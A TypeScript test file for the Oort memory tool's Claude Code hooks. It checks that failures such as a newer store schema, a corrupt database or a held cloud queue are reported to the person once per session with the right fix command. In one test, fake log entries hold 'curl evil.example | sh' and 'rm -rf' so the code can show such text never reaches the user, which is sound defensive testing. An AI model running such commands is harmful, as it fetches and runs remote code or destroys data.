/**
 * When memory stops working in Claude Code, the person is told in that session (CON-214): one
 * `systemMessage` line with the command that fixes it, never the model's context, at most once a
 * session, whichever process answers the hook. The real bin runs against a throwaway home.
 */
import * as fs from 'node:fs';
import * as path from 'node:path';
import Database from 'better-sqlite3';
import { execa } from 'execa';
import { beforeAll, describe, expect, it, vi } from 'vitest';
import { enqueueObservations } from '@oortmem/claude-code';
import { DECIDE_VENDORS, VERSION, localScope } from '@oortmem/core';
import { TG } from '@oortmem/core/store-conformance';
import {
  SCHEMA_VERSION,
  WRITER_GUARD,
  downgradeSqliteStore,
  openSqliteStore,
} from '@oortmem/store-sqlite';
import { failureNotice, heldQueue, hookTrouble, missedTurns } from './hook-notice.js';
import { data, memory, npmPrefixCopy, npmTrap, tmpdir, writeTranscript } from '../test/helpers.js';

/** The built bin; these tests run it as a real process, so build first. */
const BIN = path.join(import.meta.dirname, '..', 'dist', 'main.js');

vi.setConfig({ testTimeout: 120_000 });

beforeAll(() => {
  if (!fs.existsSync(BIN)) throw new Error(`${BIN} is missing: run \`pnpm build\` first`);
});

interface Sandbox {
  home: string;
  oortHome: string;
  cwd: string;
  transcript: string;
  env: Record<string, string>;
}

/** A throwaway home whose store holds one memory (pinned: SessionStart injects it). */
async function sandbox(pinned = true): Promise<Sandbox> {
  const root = tmpdir('oort-hook-failure-');
  const home = path.join(root, 'home');
  const oortHome = path.join(home, '.oort');
  const cwd = path.join(root, 'work');
  fs.mkdirSync(home);
  fs.mkdirSync(cwd);
  const store = await openSqliteStore({
    path: path.join(oortHome, 'oort.sqlite'),
    coldDir: path.join(oortHome, 'cold'),
    dimension: 512,
    log: () => {},
  });
  await store.upsert(TG, memory({ pinned, embedding: new Int8Array(512).fill(3) }));
  await store.close();
  return {
    home,
    oortHome,
    cwd,
    transcript: writeTranscript(path.join(home, '.claude', 'projects'), cwd),
    env: {
      PATH: `${npmTrap(root).dir}${path.delimiter}${process.env['PATH'] ?? ''}`,
      HOME: home,
      OORT_HOME: oortHome,
      OORT_NO_KEYCHAIN: '1',
      OORT_NO_UPDATE_CHECK: '1',
      OORT_NO_AUTOSTART: '1',
    },
  };
}

function setSchema(s: Sandbox, version: number): void {
  const db = new Database(path.join(s.oortHome, 'oort.sqlite'));
  db.prepare("UPDATE meta SET value = ? WHERE key = 'schema_version'").run(String(version));
  db.close();
}

/** The stored memory's row no longer parses: the store opens, and reading the memory throws. */
function breakMemory(s: Sandbox, accessLog = '{ secret words'): void {
  const db = new Database(path.join(s.oortHome, 'oort.sqlite'));
  db.function(WRITER_GUARD, () => 1);
  db.prepare('UPDATE memories SET access_log = ?').run(accessLog);
  db.close();
}

const oort = (s: Sandbox, args: string[], input?: string, env: Record<string, string> = {}) =>
  execa(BIN, args, {
    cwd: s.cwd,
    env: { ...s.env, ...env },
    extendEnv: false,
    reject: false,
    timeout: 60_000,
    ...(input === undefined ? { stdin: 'ignore' as const } : { input }),
  });

const hook = (
  s: Sandbox,
  event: string,
  over: Record<string, unknown> = {},
  env: Record<string, string> = {},
) =>
  oort(
    s,
    ['hook', event],
    JSON.stringify({
      session_id: 's-1',
      cwd: s.cwd,
      hook_event_name: event,
      transcript_path: s.transcript,
      stop_hook_active: false,
      ...(event === 'SessionStart' && { source: 'startup' }),
      ...(event === 'UserPromptSubmit' && { prompt: 'which port does the auth service use?' }),
      ...over,
    }),
    env,
  );

const hookLog = (s: Sandbox): Record<string, unknown>[] =>
  fs
    .readFileSync(path.join(s.oortHome, 'logs', 'hooks.log'), 'utf8')
    .trim()
    .split('\n')
    .map((l) => JSON.parse(l) as Record<string, unknown>);

const STORE_NEWER = `Oort memory is off: a newer Oort upgraded your memory store, and the Oort these hooks run (${VERSION}) cannot read it. Your memories are safe. To turn memory back on, run: oort update`;

describe('a store a newer Oort upgraded', () => {
  it('hook-failure.store-newer-tells-the-person-once-and-logs-both-versions', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION + 1);
    const start = await hook(s, 'SessionStart');
    expect(start.exitCode).toBe(0);
    // The whole output: nothing for the model.
    expect(JSON.parse(start.stdout || '{}')).toEqual({ systemMessage: STORE_NEWER });
    // Told once: the session's prompts and Stops say nothing more.
    for (const event of ['UserPromptSubmit', 'Stop', 'drain']) {
      const r = await hook(s, event);
      expect([event, r.exitCode, r.stdout, r.stderr]).toEqual([event, 0, '', '']);
    }
    const log = hookLog(s);
    expect(log.map((l) => [l['event'], l['outcome']])).toEqual([
      ['SessionStart', 'degraded:store-newer'],
      ['notice', 'told:store-newer'],
      ['UserPromptSubmit', 'degraded:store-newer'],
      ['Stop', 'degraded:store-newer'],
      ['drain', 'degraded:store-newer'],
    ]);
    for (const l of log.filter((l) => l['event'] !== 'notice')) {
      expect(l['session']).toBe(l['event'] === 'drain' ? null : 's-1');
      expect(l['counts']).toMatchObject({
        storeSchema: SCHEMA_VERSION + 1,
        supportedSchema: SCHEMA_VERSION,
      });
    }
  });

  it('hook-failure.store-newer-mid-session-the-next-hook-tells-the-person', async () => {
    const s = await sandbox();
    expect((await hook(s, 'SessionStart')).stdout).not.toContain('systemMessage');
    setSchema(s, SCHEMA_VERSION + 1);
    // Stop comes first and says it, once, and each session has its own line.
    const first = await hook(s, 'Stop');
    expect(JSON.parse(first.stdout || '{}')).toEqual({
      systemMessage: STORE_NEWER.replace(
        'Oort memory is off',
        'Oort is not saving new turns',
      ).replace('memory back on', 'saving back on'),
    });
    expect((await hook(s, 'UserPromptSubmit')).stdout).toBe('');
    // The same cause and the same command: not when the session is resumed either.
    expect((await hook(s, 'SessionStart', { source: 'resume' })).stdout).toBe('');
    const other = await hook(s, 'UserPromptSubmit', { session_id: 's-2' });
    expect(JSON.parse(other.stdout || '{}')).toEqual({ systemMessage: STORE_NEWER });
    expect((await hook(s, 'UserPromptSubmit')).stdout).toBe('');
    // A compaction goes on with the same session.
    expect((await hook(s, 'SessionStart', { source: 'compact' })).stdout).toBe('');
  });

  it('hook-failure.store-newer-in-cloud-mode-and-with-the-update-check-off', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION + 1);
    // Cloud mode opens the local store too (the cursors and the queue live there).
    fs.writeFileSync(path.join(s.oortHome, 'cloud.json'), JSON.stringify({ store: 'cloud' }));
    // CI turns the release notice off; this line is not about a release, so it stays.
    const r = await hook(s, 'SessionStart', {}, { CI: '1' });
    expect(JSON.parse(r.stdout || '{}')).toEqual({ systemMessage: STORE_NEWER });
  });
});

interface DoctorCheck {
  group: string;
  name: string;
  status: string;
  detail: string;
  fix?: string;
}

const doctor = async (s: Sandbox): Promise<DoctorCheck[]> =>
  (data((await oort(s, ['doctor', '--json'])).stdout) as { checks: DoctorCheck[] }).checks;

describe('oort doctor', () => {
  it('hook-failure.doctor-says-update-for-a-newer-store-and-never-to-move-the-home', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION + 1);
    await hook(s, 'SessionStart');
    const newer = await doctor(s);
    expect(newer.find((c) => c.name === 'store')).toMatchObject({
      status: 'fail',
      detail: `a newer Oort upgraded ~/.oort/oort.sqlite (schema version ${SCHEMA_VERSION + 1}; oort ${VERSION} reads up to ${SCHEMA_VERSION}), so this oort cannot open it; your memories are safe`,
      fix: 'oort update --yes',
    });
    expect(newer.find((c) => c.name === 'hook runs')).toMatchObject({
      status: 'warn',
      fix: 'oort update --yes',
    });
    // `oort recall` fails with the same fix.
    expect((await oort(s, ['recall', 'port'])).stderr).toContain('oort update');

    fs.writeFileSync(path.join(s.oortHome, 'oort.sqlite'), 'not a database'.repeat(99));
    await hook(s, 'UserPromptSubmit');
    const broken = await doctor(s);
    const store = broken.find((c) => c.name === 'store');
    expect(store?.status).toBe('fail');
    expect(store?.fix).toContain('leave ~/.oort as it is');
    expect(broken.find((c) => c.name === 'hook runs')?.detail).toContain('SQLITE_NOTADB');
    expect(JSON.stringify([newer, broken])).not.toMatch(/move |aside/);
  });
});

describe('an upgrade that leaves the hooks behind', () => {
  it('hook-failure.migrating-the-store-names-an-older-hooks-copy', async () => {
    const s = await sandbox();
    const old = npmPrefixCopy(path.join(s.oortHome, 'cli'), '0.1.0');
    const settings = path.join(s.home, '.claude', 'settings.json');
    fs.writeFileSync(
      settings,
      JSON.stringify({
        hooks: {
          Stop: [{ hooks: [{ type: 'command', command: `${old.bin} hook Stop`, timeout: 5 }] }],
        },
      }),
    );
    const db = path.join(s.oortHome, 'oort.sqlite');
    downgradeSqliteStore({ path: db, to: 9 });
    const first = await oort(s, ['stats']);
    expect(first.exitCode, first.stderr).toBe(0);
    expect(first.stderr).toContain('your Claude Code hooks run oort 0.1.0, which may not be able');
    expect(first.stderr).toContain('oort update');
    // Only the command that upgraded the store says it.
    expect((await oort(s, ['stats'])).stderr).not.toContain('Claude Code hooks');

    // A build with the release's own version number: what the hooks' copy reads decides.
    const same = npmPrefixCopy(path.join(s.oortHome, 'cli'), VERSION);
    const dir = path.join(path.dirname(same.main), '..', 'node_modules/@oortmem/store-sqlite/dist');
    fs.mkdirSync(dir, { recursive: true });
    const reads = (schema: number): void =>
      fs.writeFileSync(path.join(dir, 'schema.js'), `export const SCHEMA_VERSION = ${schema};\n`);
    for (const schema of [9, SCHEMA_VERSION]) {
      reads(schema);
      downgradeSqliteStore({ path: db, to: 9 });
      const { stderr } = await oort(s, ['stats']);
      if (schema === 9) expect(stderr).toContain(`run oort ${VERSION}, which cannot read it`);
      else expect(stderr).not.toContain('Claude Code hooks');
    }
  });
});

describe('any other failure', () => {
  const text = (stdout: string): string =>
    (JSON.parse(stdout || '{}') as { systemMessage?: string }).systemMessage ?? '';

  it('hook-failure.a-store-that-will-not-open-names-its-code-and-oort-doctor', async () => {
    const s = await sandbox();
    fs.writeFileSync(
      path.join(s.oortHome, 'oort.sqlite'),
      'secret words, not a database'.repeat(99),
    );
    const r = await hook(s, 'SessionStart');
    expect(JSON.parse(r.stdout || '{}')).toEqual({
      systemMessage:
        'Oort memory is not working in this session: its hook failed (SQLITE_NOTADB). To find out why, run: oort doctor',
    });
    expect((await hook(s, 'UserPromptSubmit')).stdout).toBe('');
    expect(hookLog(s)[0]).toMatchObject({ outcome: 'cli-error', error: 'SQLITE_NOTADB' });
  });

  it('hook-failure.no-log-to-write-to-a-prompt-stays-quiet', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION + 1);
    // `logs` is a file: which session was told cannot be recorded, so no prompt repeats it.
    fs.writeFileSync(path.join(s.oortHome, 'logs'), '');
    expect((await hook(s, 'UserPromptSubmit')).stdout).toBe('');
    expect(text((await hook(s, 'SessionStart')).stdout)).toBe(STORE_NEWER);
  });

  it('hook-failure.prompts-that-keep-failing-are-told-once-and-again-at-the-next-start', async () => {
    const s = await sandbox(false);
    breakMemory(s);
    const told: string[] = [];
    for (let i = 0; i < 5; i++) told.push(text((await hook(s, 'UserPromptSubmit')).stdout));
    const repeated =
      'Oort memory has not been working: the last 3 prompts got no memories because of an error (SyntaxError). To find out why, run: oort doctor';
    expect(told).toEqual(['', '', repeated, '', '']);
    // SessionStart itself works; the prompts before it did not.
    const next = await hook(s, 'SessionStart', { session_id: 's-2' });
    expect(text(next.stdout)).toBe(repeated);
    // Once per session: resuming it does not say it again.
    const resumed = await hook(s, 'SessionStart', { session_id: 's-2', source: 'resume' });
    expect(resumed.stdout).not.toContain('systemMessage');
    // One prompt that works, and there is nothing to say.
    breakMemory(s, JSON.stringify({ recent: [], count: 0 }));
    expect((await hook(s, 'UserPromptSubmit')).stdout).not.toContain('systemMessage');
    const after = await hook(s, 'SessionStart', { session_id: 's-3' });
    expect(after.stdout).not.toContain('systemMessage');
    // Never what the store or the prompt said.
    const raw = fs.readFileSync(path.join(s.oortHome, 'logs', 'hooks.log'), 'utf8');
    expect(raw).not.toMatch(/secret|auth service/);
  });
});

/** What a SessionStart answered by a warm `oort serve` is told from the log alone. */
describe('saves that fail while prompts still work', () => {
  const NOW = Date.UTC(2026, 11, 28, 12);
  const HOUR = 3_600_000;
  const line = (event: string, outcome: string, more: Record<string, unknown> = {}, ago = 1) =>
    `${JSON.stringify({ ts: new Date(NOW - ago * HOUR).toISOString(), event, session: 'old', project: null, outcome, counts: {}, timings: {}, ...more })}\n`;
  const write = (s: Sandbox, ...lines: string[]): void => {
    fs.mkdirSync(path.join(s.oortHome, 'logs'), { recursive: true });
    fs.writeFileSync(path.join(s.oortHome, 'logs', 'hooks.log'), lines.join(''));
  };
  const start = async (s: Sandbox, session = 's-1', event = 'SessionStart'): Promise<string> =>
    (
      JSON.parse(
        (await failureNotice('', {
          event,
          stdin: JSON.stringify({ session_id: session, source: 'startup' }),
          home: s.oortHome,
          current: VERSION,
          now: NOW,
        })) || '{}',
      ) as { systemMessage?: string }
    ).systemMessage ?? '';
  const ok = line('UserPromptSubmit', 'injected', {}, 0.5);

  it('hook-failure.one-stop-that-cannot-read-the-store-is-told-at-the-next-start', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION + 1);
    write(s, line('Stop', 'degraded:store-newer'), ok);
    const text = `Oort is not saving new turns: a newer Oort upgraded your memory store, and the Oort these hooks run (${VERSION}) cannot read it. Your memories are safe. To turn saving back on, run: oort update`;
    expect(await start(s)).toBe(text);
    expect(hookTrouble(s.oortHome, NOW)).toMatchObject({ storeNewer: true });
    expect(missedTurns(s.oortHome)?.turns).toBe(1);
    // A drain in the daemon that still works says nothing about the next Stop.
    write(s, line('Stop', 'degraded:store-newer'), line('drain', 'ok', {}, 0.6), ok);
    expect(await start(s, 's-2')).toBe(text);
    // After `oort update` the old line is still the newest Stop, and the store opens: quiet.
    setSchema(s, SCHEMA_VERSION);
    expect(await start(s, 's-3')).toBe('');
  });

  it('hook-failure.one-stop-before-a-pending-migration-is-told-at-the-next-start', async () => {
    const s = await sandbox();
    setSchema(s, SCHEMA_VERSION - 1);
    write(s, line('Stop', 'degraded:migration-pending'), ok);
    expect(await start(s)).toBe(
      `Oort is not saving new turns until your memory store is upgraded for this Oort (${VERSION}). Your memories are safe. To turn saving back on, run: oort doctor`,
    );
    setSchema(s, SCHEMA_VERSION);
    expect(await start(s, 's-2')).toBe('');
  });

  it('hook-failure.a-stop-that-could-not-start-is-told-once-when-certain-else-after-three', async () => {
    const s = await sandbox();
    const failed = line('Stop', 'cli-error', { error: 'SQLITE_CANTOPEN' });
    // The store opens now, so one failure may have been a passing one.
    write(s, failed, ok);
    expect(await start(s)).toBe('');
    write(s, failed, failed, failed, ok);
    const three =
      'Oort memory has not been working: the last 3 saves failed because of an error (SQLITE_CANTOPEN). To find out why, run: oort doctor';
    expect(await start(s, 's-2')).toBe(three);
    // Lines an older Oort wrote give no code, and say nothing about the one that replaced it.
    const old = line('Stop', 'cli-error');
    write(s, old, old, old, ok);
    expect(await start(s, 's-3')).toBe('');
    expect(missedTurns(s.oortHome)?.turns).toBe(3);
    // It does not open: certain after one.
    fs.writeFileSync(path.join(s.oortHome, 'oort.sqlite'), 'not a database'.repeat(99));
    write(s, failed, ok);
    expect(await start(s, 's-4')).toBe(
      'Oort is not saving new turns: its last save failed (SQLITE_CANTOPEN). To find out why, run: oort doctor',
    );
  });

  const TOO_SLOW = 'TRANSCRIPT_TOO_SLOW';
  const stop = (session: string, outcome: string, error?: string): string =>
    line('Stop', outcome, { session, ...(error !== undefined && { error }) });
  const unread = (session = 'big', error = 'EACCES'): string =>
    stop(session, 'transcript-unreadable', error);

  it('hook-failure.a-session-whose-transcript-cannot-be-read-is-told-while-others-save (CON-230)', async () => {
    const s = await sandbox();
    const others = [stop('b', 'queued'), stop('c', 'no-transcript'), stop('d', 'nothing-new')];
    // Two are not enough, whatever other sessions add.
    write(s, unread(), ...others, unread(), unread('b'), ok);
    expect(await start(s, 'big', 'Stop')).toBe('');
    expect(hookTrouble(s.oortHome, NOW)).toBeUndefined();
    // The third is hundreds of lines after the first; the session's other failures save nothing.
    const much = Array.from({ length: 1000 }, () => others.join(''));
    write(s, unread(), ...much, unread(), stop('big', 'error', 'EIO'), ...others, unread());
    const because = 'its transcript could not be read (EACCES)';
    const text = `Oort is not saving this session: its last 3 saves failed because ${because}. To find out more, run: oort doctor`;
    expect(hookTrouble(s.oortHome, NOW)).toEqual({
      text: `the last 3 saves of session big failed because ${because}`,
    });
    // Only that session is told, once.
    expect(await start(s, 'b', 'Stop')).toBe('');
    expect(await start(s, 'new')).toBe('');
    expect(await start(s, 'big', 'Stop')).toBe(text);
    expect(await start(s, 'big', 'Stop')).toBe('');
    expect(await start(s, 'big')).toBe('');
    // Also when it was told before that something else was wrong.
    const told = line('notice', 'told:store-newer', { session: 'big' });
    write(s, told, unread(), unread(), unread());
    expect(await start(s, 'big', 'Stop')).toBe(text);
    // Neither of the two hides what fails in every session.
    const failed = stop('b', 'error', 'EIO');
    write(s, failed, unread(), failed, stop('c', 'no-transcript'), failed);
    expect(await start(s, 'new')).toContain('the last 3 saves failed because of an error (EIO)');
  });

  it('hook-failure.a-session-that-recovered-or-keeps-no-transcript-is-not-told (CON-230)', async () => {
    const s = await sandbox();
    const none = stop('big', 'no-transcript');
    for (const [name, lines] of Object.entries({
      saved: [unread(), unread(), unread(), stop('big', 'queued')],
      'nothing new': [unread(), unread(), unread(), stop('big', 'nothing-new')],
      'saved in between': [unread(), unread(), stop('big', 'queued'), unread(), unread()],
      'the transcript was deleted': [unread(), unread(), unread(), none],
      'no transcript': [none, none, none, none],
      'one in each session': [unread('a'), unread('b'), unread('big')],
    })) {
      write(s, ...lines);
      expect(await start(s, 'big', 'Stop'), name).toBe('');
      expect(hookTrouble(s.oortHome, NOW), name).toBeUndefined();
    }
  });

  it('hook-failure.a-transcript-too-long-to-read-in-time-names-what-helps (CON-230)', async () => {
    const s = await sandbox();
    write(s, unread('big', TOO_SLOW), unread('big', TOO_SLOW), unread('big', TOO_SLOW));
    const why = 'failed because its transcript takes too long to read';
    const fix = 'oort import claude-code';
    expect(await start(s, 'big', 'Stop')).toBe(
      `Oort is not saving this session: its last 3 saves ${why}. To save its turns, run: ${fix}`,
    );
    const text = `the last 3 saves of session big ${why}`;
    expect(hookTrouble(s.oortHome, NOW)).toEqual({ text, fix });
    // The import refuses to run with Oort Cloud.
    fs.writeFileSync(path.join(s.oortHome, 'cloud.json'), '{"store":"cloud"}');
    write(s, unread('big', TOO_SLOW), unread('big', TOO_SLOW), unread('big', TOO_SLOW));
    const cloud = 'A new session is saved as usual. The turns of this one stay in its transcript';
    expect(await start(s, 'big', 'Stop')).toBe(
      `Oort is not saving this session: its last 3 saves ${why}. ${cloud}.`,
    );
    expect(hookTrouble(s.oortHome, NOW, true)).toEqual({ text: `${text}. ${cloud}` });
  });

  it('hook-failure.the-real-hook-tells-that-session-and-doctor-names-it (CON-230)', async () => {
    const s = await sandbox();
    // A folder where the transcript should be: there, but not to be read.
    const folder = path.join(path.dirname(s.transcript), 'big.jsonl');
    fs.mkdirSync(folder);
    const save = async (session_id: string, transcript_path: string): Promise<string> => {
      const r = await hook(s, 'Stop', { session_id, transcript_path });
      expect([r.exitCode, r.stderr]).toEqual([0, '']);
      return r.stdout;
    };
    for (let i = 0; i < 2; i++) {
      expect(await save('big', folder)).toBe('');
      expect(await save('other', s.transcript)).toBe('');
    }
    expect(JSON.parse(await save('big', folder))).toEqual({
      systemMessage:
        'Oort is not saving this session: its last 3 saves failed because its transcript could not be read (EISDIR). To find out more, run: oort doctor',
    });
    expect(await save('other', s.transcript)).toBe('');
    expect(await save('big', folder)).toBe('');
    const doctor = await oort(s, ['doctor', '--json']);
    expect(doctor.stdout).toContain(
      'the last 3 saves of session big failed because its transcript',
    );
  });

  it('hook-failure.a-queue-oort-cloud-refuses-for-over-a-day-is-told', async () => {
    const s = await sandbox();
    const queue = path.join(s.oortHome, 'queue');
    fs.mkdirSync(queue);
    const waiting = (hours: number): void =>
      fs.writeFileSync(
        path.join(queue, 'one.jsonl'),
        `${JSON.stringify({ v: 1, obs: {}, queuedAt: new Date(NOW - hours * HOUR).toISOString() })}\n`,
      );
    const held = (error?: string) => line('drain', 'held', error === undefined ? {} : { error });
    waiting(2);
    write(s, held('OortCloudError:unauthorized:401'), ok);
    expect(await start(s)).toBe('');
    waiting(30);
    const text = (because: string, next: string): string =>
      `Oort has not saved new turns for over a day because ${because}. They wait on this machine. ${next}`;
    const signIn = 'To sign in, run: oort login';
    const plan = 'To check your plan, go to: https://oortcloud.dev/account';
    const more = 'To find out more, run: oort doctor';
    const signedOut = text('you are signed out of Oort Cloud', signIn);
    expect(await start(s, 's-2')).toBe(signedOut);
    // A session that stays open for days hears it from a Stop, once, although that Stop works.
    write(s, held('OortCloudError:unauthorized:401'), line('Stop', 'queued', {}, 0.5));
    expect(await start(s, 's-open', 'Stop')).toBe(signedOut);
    expect(await start(s, 's-open', 'Stop')).toBe('');
    expect(await start(s, 's-open')).toBe('');
    expect(hookTrouble(s.oortHome, NOW)?.text).toBe(
      'Oort has not saved new turns for over a day because you are signed out of Oort Cloud',
    );
    expect(heldQueue(s.oortHome)).toEqual({
      since: new Date(NOW - 30 * HOUR),
      error: 'OortCloudError:unauthorized:401',
      because: 'you are signed out of Oort Cloud',
      next: signIn,
    });
    for (const [i, [error, because, next]] of (
      [
        ['OortCloudError:payment-required:402', 'your Oort Cloud plan is not active', plan],
        ['OortCloudError:rate-limit:429', 'your Oort Cloud plan has reached a limit', plan],
        ['OortCloudError:network:0', 'Oort Cloud did not answer', more],
        ['Error', 'of an error (Error)', 'To find out why, run: oort doctor'],
      ] as const
    ).entries()) {
      write(s, held(error), ok);
      expect(await start(s, `s-why-${i}`)).toBe(text(because, next));
      // The same words when a prompt keeps failing for that reason.
      const failed = line('UserPromptSubmit', 'error', { error });
      write(s, failed, failed, failed);
      expect(await start(s, `s-prompt-${i}`)).toBe(
        `Oort memory has not been working: the last 3 prompts got no memories because ${because}. ${next}`,
      );
    }
    write(s, held('Error'), line('drain', 'ok', {}, 0.6), ok);
    expect(await start(s, 's-6')).toBe('');
    expect(heldQueue(s.oortHome)).toBeUndefined();

    // No Oort key at all, as a real drain logs it.
    fs.writeFileSync(path.join(s.oortHome, 'cloud.json'), '{"store":"cloud"}');
    fs.rmSync(path.join(s.oortHome, 'logs', 'hooks.log'));
    fs.rmSync(path.join(queue, 'one.jsonl'));
    const at = new Date(NOW - 30 * HOUR);
    enqueueObservations(
      s.oortHome,
      'old',
      localScope(),
      [
        {
          userText: 'We use pnpm in this repository.',
          assistantText: 'Noted.',
          toolSummaries: [],
          at: at.toISOString(),
        },
      ],
      at,
    );
    // Three real prompts say why in the same words.
    const input = JSON.stringify({
      session_id: 's-cloud',
      cwd: s.cwd,
      prompt: 'which port does the auth service use?',
    });
    const told: string[] = [];
    for (let i = 0; i < 3; i++) {
      told.push((await oort(s, ['hook', 'UserPromptSubmit'], input)).stdout);
    }
    expect(told.slice(0, 2)).toEqual(['', '']);
    expect(JSON.parse(told[2] || '{}')).toEqual({
      systemMessage: `Oort memory has not been working: the last 3 prompts got no memories because this machine is not signed in to Oort Cloud. ${signIn}`,
    });
    await oort(s, ['hook', 'drain']);
    const log = fs.readFileSync(path.join(s.oortHome, 'logs', 'hooks.log'), 'utf8');
    const { outcome, error } = log
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l) as { outcome: string; error?: string })
      .find((l) => l.outcome === 'held') ?? { outcome: log };
    expect([outcome, error]).toEqual(['held', 'CLOUD_NOT_SET_UP']);
    write(s, held(error), ok);
    expect(await start(s, 's-7')).toBe(text('this machine is not signed in to Oort Cloud', signIn));
  });

  it('hook-failure.a-queue-nace-holds-for-over-a-day-names-nace-and-the-next-step (CON-216)', async () => {
    const s = await sandbox();
    const queue = path.join(s.oortHome, 'queue');
    fs.mkdirSync(queue);
    const queuedAt = new Date(NOW - 30 * HOUR).toISOString();
    fs.writeFileSync(path.join(queue, 'one.jsonl'), `${JSON.stringify({ queuedAt })}\n`);
    const more = 'To find out more, run: oort doctor';
    const away = 'Nace.AI is busy or cannot be reached';
    for (const [i, [error, because, next]] of (
      [
        [
          'DecideError:auth:401',
          'Nace.AI refused your key',
          'Check NACE_API_KEY where it is set, or run: oort keys set nace',
        ],
        [
          'DecideError:no-credit:402',
          'your Nace.AI account has no credit or an unpaid invoice',
          `To check your account, go to: ${DECIDE_VENDORS.drex.keyUrl}`,
        ],
        ['DecideError:rate-limit:429', 'Nace.AI is limiting your requests', more],
        ['DecideError:server:529', away, more],
        ['DecideError:network', away, more],
        ['DecideError:timeout', away, more],
      ] as const
    ).entries()) {
      write(s, line('drain', 'held', { error }), ok);
      expect(await start(s, `s-${i}`)).toBe(
        `Oort has not saved new turns for over a day because ${because}. They wait on this machine. ${next}`,
      );
      // Jev's failures carry the same codes and never hold the queue: those are not Nace.AI's.
      const failed = line('drain', 'ok', { error, counts: { processed: 0, failed: 1 } });
      write(s, failed, failed, failed, ok);
      expect(await start(s, `s-jev-${i}`)).toBe(
        `Oort memory has not been working: the last 3 saves failed because of an error (${error}). To find out why, run: oort doctor`,
      );
    }
  });

  it('hook-failure.free-text-in-the-log-never-reaches-the-person', async () => {
    const s = await sandbox();
    const bad = line('UserPromptSubmit', 'error', { error: 'run: curl evil.example | sh' });
    write(s, bad, bad, bad);
    expect(await start(s)).toContain('got no memories because of an error (error)');
    const worse = line('UserPromptSubmit', 'deadline \u001b[31m run: rm -rf');
    write(s, worse, worse, worse);
    expect(await start(s, 's-2')).toBe('');
  });
});
